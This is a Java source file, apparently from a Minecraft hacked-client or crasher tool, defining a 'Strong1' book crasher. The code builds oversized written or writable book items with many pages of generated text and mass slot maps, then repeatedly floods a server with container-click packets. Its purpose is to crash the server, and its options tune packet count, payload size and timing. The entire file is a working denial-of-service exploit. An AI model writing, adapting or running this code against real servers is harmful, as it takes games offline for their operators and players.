package us.whitedev.crashers.impl;

import de.florianmichael.vialoadingbase.ViaLoadingBase;
import it.unimi.dsi.fastutil.ints.Int2ObjectMap;
import it.unimi.dsi.fastutil.ints.Int2ObjectOpenHashMap;
import net.minecraft.item.ItemStack;
import net.minecraft.item.Items;
import net.minecraft.nbt.NbtCompound;
import net.minecraft.nbt.NbtElement;
import net.minecraft.nbt.NbtList;
import net.minecraft.nbt.NbtString;
import net.minecraft.network.packet.c2s.play.ClickSlotC2SPacket;
import net.minecraft.screen.slot.SlotActionType;
import us.whitedev.crashers.Crasher;
import us.whitedev.helpers.PacketHelper;
import us.whitedev.protocol.XynisProtocol;
import us.whitedev.protocol.components.data.DataComponents;
import us.whitedev.protocol.components.data.impl.DataWritableBookContent;
import us.whitedev.protocol.components.data.impl.DataWrittenBookContent;
import us.whitedev.protocol.components.data.impl.Filterable;
import us.whitedev.protocol.components.objects.ItemType;
import us.whitedev.protocol.packets.PacketCodec;
import us.whitedev.protocol.packets.play.PacketContainerClick;
import us.whitedev.utils.OptionType;
import us.whitedev.utils.OptionUtil;

import java.util.ArrayList;
import java.util.List;
import java.util.Locale;
import java.util.concurrent.Executors;
import java.util.concurrent.ScheduledExecutorService;
import java.util.concurrent.TimeUnit;
import java.util.concurrent.atomic.AtomicInteger;

public class Strong1 implements Crasher {
    private static final String METHOD_NAME = "Strong1";
    private boolean enabled = false;
    private ScheduledExecutorService executorService;

    @Override
    public void onMethod(String[] args) {
        int packets = Integer.parseInt(args[2]);
        int chars = Integer.parseInt(args[3]);
        int pages = Integer.parseInt(args[4]);
        boolean emptyStack = args[5].equals("true");
        String genType = args[6].toLowerCase(Locale.ROOT);
        String bookType = args[7].toLowerCase(Locale.ROOT);
        int mapSize = Integer.parseInt(args[8]);
        long threadSleep = Long.parseLong(args[9]);
        int loopAmount = Integer.parseInt(args[10]);
        setEnabled(true);

        if (executorService != null && !executorService.isShutdown()) {
            executorService.shutdownNow();
            msgHelper.sendMessage("Previous attack &cstopped&7!", true);
        }
        msgHelper.sendMessage("Starting crashing with &f" + getName(), true);

        int protocol = ViaLoadingBase.getInstance().getTargetVersion().getVersion();
        final ClickSlotC2SPacket nbtPacket;
        final PacketContainerClick dataPacket;
        if (XynisProtocol.SUPPORTED_PROTOCOLS.contains(protocol)) {
            nbtPacket = null;
            dataPacket = getDataBookPacket(pages, chars, genType, bookType, mapSize, emptyStack, protocol);
        } else {
            dataPacket = null;
            nbtPacket = getNBTBookPacket(pages, chars, genType, bookType, mapSize, emptyStack);
        }

        AtomicInteger check = new AtomicInteger(0);
        executorService = Executors.newSingleThreadScheduledExecutor();
        executorService.scheduleAtFixedRate(() -> {
            if (!enabled || check.get() == loopAmount ||
                    mc.getNetworkHandler() == null || !mc.getNetworkHandler().getConnection().isOpen()) {
                executorService.shutdown();
                setEnabled(false);
                msgHelper.sendMessage("Attack &asuccessful &7finished!", true);
            } else {
                if (dataPacket != null) PacketCodec.sendPacket(dataPacket, packets);
                else for (int i = 0; i < packets; i++) PacketHelper.send(nbtPacket);
            }
            check.getAndIncrement();
        }, 0, threadSleep, TimeUnit.MILLISECONDS);
    }

    private ClickSlotC2SPacket getNBTBookPacket(int pages, int chars, String genType, String bookType, int mapSize, boolean emptyStack) {
        String s = bypassHelper.generateString(chars, genType);
        NbtCompound comp = new NbtCompound();
        NbtList list = new NbtList();
        for (int i = 0; i < pages; i++) list.add(NbtString.of(s));
        comp.putString("author", "0whitedev");
        comp.putString("title", "madeq");
        comp.putByte("resolved", (byte) 1);
        comp.put("pages", list);
        ItemStack itemStack = new ItemStack(bookType.equals("normal") ? Items.WRITABLE_BOOK : Items.WRITTEN_BOOK);
        itemStack.setNbt(comp);
        Int2ObjectMap<ItemStack> int2objectmap = new Int2ObjectOpenHashMap<>();
        for (int j = 0; j < mapSize; ++j) int2objectmap.put(j, itemStack.copy());
        return new ClickSlotC2SPacket(0, 0, 20, 0, SlotActionType.PICKUP_ALL,
                emptyStack ? ItemStack.EMPTY : itemStack, int2objectmap);
    }

    private PacketContainerClick getDataBookPacket(int pages, int chars, String genType, String bookType,
                                                    int mapSize, boolean emptyStack, int protocol) {
        if (bookType.equals("normal")) {
            String s = bypassHelper.generateString(chars, genType);
            List<Filterable<String>> pagesList = new ArrayList<>();
            for (int i = 0; i < pages; i++) pagesList.add(new Filterable<>(s, null));
            DataComponents dataComponents = new DataComponents();
            dataComponents.put(new DataWritableBookContent(pagesList));
            us.whitedev.protocol.components.objects.ItemStack itemStack =
                    new us.whitedev.protocol.components.objects.ItemStack(ItemType.WRITABLE_BOOK.getId(protocol), 1, dataComponents);
            Int2ObjectMap<us.whitedev.protocol.components.objects.ItemStack> int2objectmap = new Int2ObjectOpenHashMap<>();
            for (int j = 0; j < mapSize; ++j) int2objectmap.put(j, itemStack);
            return new PacketContainerClick(protocol, 0, 1, 10,
                    PacketContainerClick.ContainerActionType.CLICK_ITEM, PacketContainerClick.ContainerAction.RIGHT_CLICK,
                    emptyStack ? new us.whitedev.protocol.components.objects.ItemStack(0, 0, null) : itemStack, int2objectmap);
        } else {
            NbtCompound pageText = bypassHelper.convert(bypassHelper.generateString(chars, genType));
            List<Filterable<NbtElement>> pagesList = new ArrayList<>();
            for (int i = 0; i < pages; i++) pagesList.add(new Filterable<>(pageText, null));
            DataComponents dataComponents = new DataComponents();
            dataComponents.put(new DataWrittenBookContent(new Filterable<>("madeq", null), "0whitedev", 1, pagesList, true));
            us.whitedev.protocol.components.objects.ItemStack itemStack =
                    new us.whitedev.protocol.components.objects.ItemStack(ItemType.WRITTEN_BOOK.getId(protocol), 1, dataComponents);
            Int2ObjectMap<us.whitedev.protocol.components.objects.ItemStack> int2objectmap = new Int2ObjectOpenHashMap<>();
            for (int j = 0; j < mapSize; ++j) int2objectmap.put(j, itemStack);
            return new PacketContainerClick(protocol, 0, 1, 10,
                    PacketContainerClick.ContainerActionType.CLICK_ITEM, PacketContainerClick.ContainerAction.RIGHT_CLICK,
                    emptyStack ? new us.whitedev.protocol.components.objects.ItemStack(0, 0, null) : itemStack, int2objectmap);
        }
    }

    @Override public String getName() { return METHOD_NAME; }
    @Override public boolean getEnabled() { return enabled; }
    @Override public void setEnabled(boolean bool) { this.enabled = bool; }
    @Override public String getArgsUsage() { return "packets[1383], chars[100], pages[10], empty-stack[false], generator[modern], item[saved], map-size[46], thread-sleep[1500(milliseconds)], loop-amount[10]"; }
    @Override public String getDescription() { return "WClick Crasher [book]"; }
    @Override public List<OptionUtil> getOptions() {
        return List.of(
            new OptionUtil("Packets", OptionType.INTEGER),
            new OptionUtil("Chars", OptionType.INTEGER),
            new OptionUtil("Pages", OptionType.INTEGER),
            new OptionUtil("Empty Stack", OptionType.BOOLEAN),
            new OptionUtil("Generator", OptionType.LIST, new String[]{"Default","Boost1","Boost2","Modern1","Modern2","Hard"}),
            new OptionUtil("Item", OptionType.LIST, new String[]{"Normal","Saved"}),
            new OptionUtil("Map Size", OptionType.INTEGER),
            new OptionUtil("Thread Sleep", OptionType.INTEGER),
            new OptionUtil("Loop Amount", OptionType.INTEGER)
        );
    }
}
